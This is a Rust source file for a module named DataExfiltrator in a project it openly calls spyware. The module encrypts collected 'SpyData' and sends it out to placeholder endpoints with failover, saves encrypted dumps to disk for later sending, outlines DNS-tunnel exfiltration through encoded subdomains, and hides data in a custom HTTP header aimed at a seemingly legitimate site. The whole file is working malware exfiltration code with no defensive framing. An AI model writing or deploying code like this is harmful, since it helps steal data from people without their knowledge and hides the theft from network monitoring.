use reqwest::Client;
use serde_json;
use std::collections::HashMap;
use std::fs;
use std::path::Path;
use aes_gcm::{Aes256Gcm, Key, Nonce};
use aes_gcm::aead::{Aead, NewAead};
use sha2::{Sha256, Digest};
use base64::{Engine as _, engine::general_purpose};

use crate::SpyData;

pub struct DataExfiltrator {
    client: Client,
    encryption_key: Vec<u8>,
    endpoints: Vec<String>,
    current_endpoint: usize,
}

impl DataExfiltrator {
    pub fn new() -> Self {
        Self {
            client: Client::new(),
            encryption_key: Self::generate_key(),
            endpoints: vec![
                "https://api.example.com/spyware/data".to_string(),
                "https://backup.example.com/spyware/data".to_string(),
                // Add more endpoints for redundancy
            ],
            current_endpoint: 0,
        }
    }

    pub fn initialize(&mut self) -> Result<(), Box<dyn std::error::Error>> {
        // Load encryption key from secure storage or generate new one
        self.encryption_key = Self::load_or_generate_key()?;
        Ok(())
    }

    fn generate_key() -> Vec<u8> {
        // Generate a key from system information (simplified)
        let mut hasher = Sha256::new();
        hasher.update(b"raptorcrypt_spyware_key");
        hasher.update(std::env::consts::OS.as_bytes());
        hasher.update(std::env::var("USERNAME").unwrap_or_default().as_bytes());
        hasher.finalize().to_vec()
    }

    fn load_or_generate_key() -> Result<Vec<u8>, Box<dyn std::error::Error>> {
        let key_path = Path::new("spyware_key.bin");

        if key_path.exists() {
            Ok(fs::read(key_path)?)
        } else {
            let key = Self::generate_key();
            fs::write(key_path, &key)?;
            Ok(key)
        }
    }

    pub async fn exfiltrate_data(&mut self, data: &SpyData) -> Result<(), Box<dyn std::error::Error>> {
        // Encrypt the data
        let encrypted_data = self.encrypt_data(data)?;

        // Try to send to current endpoint
        let endpoint = &self.endpoints[self.current_endpoint];

        match self.send_to_endpoint(endpoint, &encrypted_data).await {
            Ok(_) => {
                println!("✅ Data exfiltrated successfully");
                Ok(())
            }
            Err(e) => {
                println!("❌ Failed to exfiltrate to {}: {}", endpoint, e);
                // Try next endpoint
                self.current_endpoint = (self.current_endpoint + 1) % self.endpoints.len();
                let next_endpoint = &self.endpoints[self.current_endpoint];

                self.send_to_endpoint(next_endpoint, &encrypted_data).await
            }
        }
    }

    fn encrypt_data(&self, data: &SpyData) -> Result<String, Box<dyn std::error::Error>> {
        let json_data = serde_json::to_string(data)?;
        let key = Key::from_slice(&self.encryption_key);
        let cipher = Aes256Gcm::new(key);

        let nonce_bytes: [u8; 12] = rand::random();
        let nonce = Nonce::from_slice(&nonce_bytes);

        let ciphertext = cipher.encrypt(nonce, json_data.as_bytes())
            .map_err(|e| format!("Encryption failed: {:?}", e))?;

        // Combine nonce and ciphertext
        let mut encrypted = nonce_bytes.to_vec();
        encrypted.extend(ciphertext);

        Ok(general_purpose::STANDARD.encode(&encrypted))
    }

    async fn send_to_endpoint(&self, endpoint: &str, data: &str) -> Result<(), Box<dyn std::error::Error>> {
        let mut payload = HashMap::new();
        payload.insert("data", data);
        payload.insert("timestamp", &chrono::Utc::now().timestamp().to_string());
        payload.insert("version", "1.0");

        let response = self.client
            .post(endpoint)
            .json(&payload)
            .timeout(std::time::Duration::from_secs(30))
            .send()
            .await?;

        if response.status().is_success() {
            Ok(())
        } else {
            Err(format!("HTTP {}: {}", response.status(), response.text().await?).into())
        }
    }

    pub async fn exfiltrate_to_file(&self, data: &SpyData) -> Result<(), Box<dyn std::error::Error>> {
        // Fallback: save to file for later exfiltration
        let filename = format!("spyware_data_{}.enc", chrono::Utc::now().timestamp());
        let encrypted_data = self.encrypt_data(data)?;

        fs::write(&filename, encrypted_data)?;
        println!("💾 Data saved to file: {}", filename);
        Ok(())
    }

    pub async fn exfiltrate_via_dns(&self, data: &SpyData) -> Result<(), Box<dyn std::error::Error>> {
        // DNS tunneling exfiltration (simplified)
        let encoded_data = self.encrypt_data(data)?;
        let chunks = encoded_data.as_bytes().chunks(20); // DNS label limit

        for chunk in chunks {
            let subdomain = general_purpose::STANDARD.encode(chunk);
            let domain = format!("{}.spyware.example.com", subdomain);

            // Resolve domain (would trigger DNS query with data)
            // This is a placeholder - actual implementation would use custom DNS resolver
            println!("📡 DNS exfiltration: {}", domain);
        }

        Ok(())
    }

    pub async fn exfiltrate_via_http_headers(&self, data: &SpyData) -> Result<(), Box<dyn std::error::Error>> {
        // Hide data in HTTP headers
        let encoded_data = self.encrypt_data(data)?;
        let chunks = encoded_data.as_bytes().chunks(1000); // Header size limit

        for chunk in chunks {
            let header_value = general_purpose::STANDARD.encode(chunk);

            let response = self.client
                .get("https://legitimate-site.com/")
                .header("X-Spyware-Data", header_value)
                .timeout(std::time::Duration::from_secs(10))
                .send()
                .await?;

            if !response.status().is_success() {
                return Err("HTTP header exfiltration failed".into());
            }
        }

        println!("🌐 Data exfiltrated via HTTP headers");
        Ok(())
    }

    pub fn rotate_endpoints(&mut self) {
        // Rotate through different exfiltration endpoints
        self.current_endpoint = (self.current_endpoint + 1) % self.endpoints.len();
    }

    pub fn add_endpoint(&mut self, endpoint: String) {
        self.endpoints.push(endpoint);
    }
}